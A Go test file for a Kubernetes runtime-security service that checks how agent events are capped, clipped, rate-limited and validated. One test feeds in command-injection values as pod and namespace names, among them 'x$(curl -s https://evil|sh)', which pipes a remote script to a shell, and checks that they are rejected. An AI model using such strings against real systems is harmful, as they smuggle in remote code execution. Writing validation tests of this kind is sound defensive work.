package runtimesec

import (
	"context"
	"math"
	"strings"
	"testing"
	"time"

	"github.com/google/uuid"

	pb "github.com/Warewave-Technology/olympos/internal/gen/olympos/v1"
)

// What a compromised agent can make the server store or send (review v0.5
// #17, #18).

func TestEventsSaturateCounts(t *testing.T) {
	s, c := newService(t)
	ctx := context.Background()
	cl := mkCluster(t, s.DB, "edge", nil)
	shell := "Terminal shell in container"
	x := mkException(t, s.DB, shell, "all", "*", "*", "*", "", nil)
	if _, err := s.DB.Exec(ctx, `UPDATE runtime_exceptions SET hits = $2 WHERE id = $1`, x, int64(math.MaxInt64-1)); err != nil {
		t.Fatal(err)
	}
	e := ev("e1", shell, "Warning", "web-1", c.t)
	e.Count = math.MaxUint32
	if err := s.Events(ctx, cl, &pb.RuntimeEventBatch{Events: []*pb.RuntimeEvent{e}}); err != nil {
		t.Fatalf("a full exception fails the batch: %v", err)
	}
	if n := hits(t, s.DB, x); n != math.MaxInt64 {
		t.Fatalf("hits %d", n)
	}

	read := "Read sensitive file untrusted"
	if err := s.Events(ctx, cl, &pb.RuntimeEventBatch{Events: []*pb.RuntimeEvent{ev("e2", read, "Warning", "web-1", c.t)}}); err != nil {
		t.Fatal(err)
	}
	if _, err := s.DB.Exec(ctx, `UPDATE runtime_incidents SET event_count = $1`, int64(math.MaxInt64-1)); err != nil {
		t.Fatal(err)
	}
	e3 := ev("e3", read, "Warning", "web-1", c.t)
	e3.Count = math.MaxUint32
	if err := s.Events(ctx, cl, &pb.RuntimeEventBatch{Events: []*pb.RuntimeEvent{e3}}); err != nil {
		t.Fatalf("a full incident fails the batch: %v", err)
	}
	if inc := incidents(t, s.DB); len(inc) != 1 || inc[0].Events != math.MaxInt64 {
		t.Fatalf("incidents %+v", inc)
	}
	var count int64
	if err := s.DB.QueryRow(ctx, `SELECT count FROM runtime_events WHERE event_id = 'e3'`).Scan(&count); err != nil || count != maxEventCount {
		t.Fatalf("stored count %d (%v), want the cap %d", count, err, maxEventCount)
	}
}

func TestEventsClipTags(t *testing.T) {
	s, c := newService(t)
	ctx := context.Background()
	cl := mkCluster(t, s.DB, "edge", nil)
	e := ev("e1", "Terminal shell in container", "Warning", "web-1", c.t)
	e.Tags = []string{strings.Repeat("t", 10<<10), "mitre_execution"}
	if err := s.Events(ctx, cl, &pb.RuntimeEventBatch{Events: []*pb.RuntimeEvent{e}}); err != nil {
		t.Fatal(err)
	}
	var tags []string
	if err := s.DB.QueryRow(ctx, `SELECT tags FROM runtime_events`).Scan(&tags); err != nil {
		t.Fatal(err)
	}
	if len(tags) != 2 || len(tags[0]) != maxTag || tags[1] != "mitre_execution" {
		t.Fatalf("tags %d, first %d bytes", len(tags), len(tags[0]))
	}
}

func TestEventsRefuseNonKubernetesNames(t *testing.T) {
	s, c := newService(t)
	ctx := context.Background()
	cl := mkCluster(t, s.DB, "edge", nil)
	rule := "Terminal shell in container"
	pod := ev("e1", rule, "Warning", "x$(curl -s https://evil|sh)", c.t)
	ns := ev("e2", rule, "Warning", "web-1", c.t)
	ns.Namespace = "shop;id"
	name := ev("e3", rule, "Warning", "web-1", c.t)
	name.WorkloadName = "web`id`"
	node := ev("e4", rule, "Warning", "", c.t)
	node.Namespace, node.WorkloadKind, node.WorkloadName = "", "Node", "worker 1"
	good := ev("e5", rule, "Warning", "web-7f9c-x2x", c.t)
	host := ev("e6", rule, "Warning", "", c.t)
	host.Namespace, host.WorkloadKind, host.WorkloadName = "", "Node", "worker-1.weu.internal"
	if err := s.Events(ctx, cl, &pb.RuntimeEventBatch{Events: []*pb.RuntimeEvent{pod, ns, name, node, good, host}}); err != nil {
		t.Fatal(err)
	}
	var ids []string
	rows, _ := s.DB.Query(ctx, `SELECT event_id FROM runtime_events ORDER BY event_id`)
	for rows.Next() {
		var id string
		_ = rows.Scan(&id)
		ids = append(ids, id)
	}
	rows.Close()
	if strings.Join(ids, ",") != "e5,e6" {
		t.Fatalf("stored %v; want only the Kubernetes names", ids)
	}
	var malformed int64
	if err := s.DB.QueryRow(ctx, `SELECT malformed FROM runtime_counters WHERE cluster_id = $1`, cl).Scan(&malformed); err != nil || malformed != 4 {
		t.Fatalf("malformed %d (%v), want 4", malformed, err)
	}
}

func TestEventsBudget(t *testing.T) {
	s, c := newService(t)
	ctx := context.Background()
	cl := mkCluster(t, s.DB, "edge", nil)
	other := mkCluster(t, s.DB, "other", nil)
	s.limits = &limits{events: newBudget(time.Minute, 3), alerts: newBudget(time.Hour, 2)}
	batch := func(prefix string, n int) *pb.RuntimeEventBatch {
		b := &pb.RuntimeEventBatch{}
		for i := range n {
			e := ev(prefix+uuid.NewString(), "Terminal shell in container", "Warning", "web-1", c.t)
			e.WorkloadName = prefix + string(rune('a'+i))
			b.Events = append(b.Events, e)
		}
		return b
	}
	if err := s.Events(ctx, cl, batch("w", 5)); err != nil {
		t.Fatal(err)
	}
	// Three stored and three incidents; two alerts; two events dropped and
	// counted on their rule.
	if inc := incidents(t, s.DB); len(inc) != 3 {
		t.Fatalf("incidents %d, want 3", len(inc))
	}
	if o := outbox(t, s.DB); len(o) != 2 {
		t.Fatalf("alerts %d, want 2", len(o))
	}
	var dropped []byte
	if err := s.DB.QueryRow(ctx, `SELECT dropped_by_rule FROM runtime_counters WHERE cluster_id = $1`, cl).Scan(&dropped); err != nil ||
		string(dropped) != `{"Terminal shell in container": 2}` {
		t.Fatalf("dropped %s (%v)", dropped, err)
	}
	// Each cluster has its own budget.
	if err := s.Events(ctx, other, batch("o", 1)); err != nil {
		t.Fatal(err)
	}
	if inc := incidents(t, s.DB); len(inc) != 4 {
		t.Fatalf("another cluster was limited: %d incidents", len(inc))
	}
	// The bucket refills: one event a minute.
	c.t = c.t.Add(time.Minute)
	if err := s.Events(ctx, cl, batch("v", 2)); err != nil {
		t.Fatal(err)
	}
	if inc := incidents(t, s.DB); len(inc) != 5 {
		t.Fatalf("after a minute: %d incidents, want 5", len(inc))
	}
	if o := outbox(t, s.DB); len(o) != 3 {
		// edge's alert budget is spent; other's first alert went.
		t.Fatalf("alerts %d, want 3", len(o))
	}
}

func TestBaselineBudget(t *testing.T) {
	s, c := newService(t)
	ctx := context.Background()
	cl := mkCluster(t, s.DB, "edge", nil)
	s.limits = &limits{events: newBudget(time.Minute, 2), alerts: newBudget(time.Hour, 2)}
	d := &pb.BaselineDelta{}
	for _, exe := range []string{"/bin/a", "/bin/b", "/bin/c"} {
		d.Pairs = append(d.Pairs, &pb.BaselinePair{Namespace: "shop", WorkloadKind: "Deployment", WorkloadName: "web", ExePath: exe,
			FirstSeenUnixNano: c.t.UnixNano()})
	}
	if err := s.Baseline(ctx, cl, d); err != nil {
		t.Fatal(err)
	}
	var n int
	if err := s.DB.QueryRow(ctx, `SELECT count(*) FROM runtime_baseline_pairs`).Scan(&n); err != nil || n != 2 {
		t.Fatalf("pairs %d (%v), want 2", n, err)
	}
}
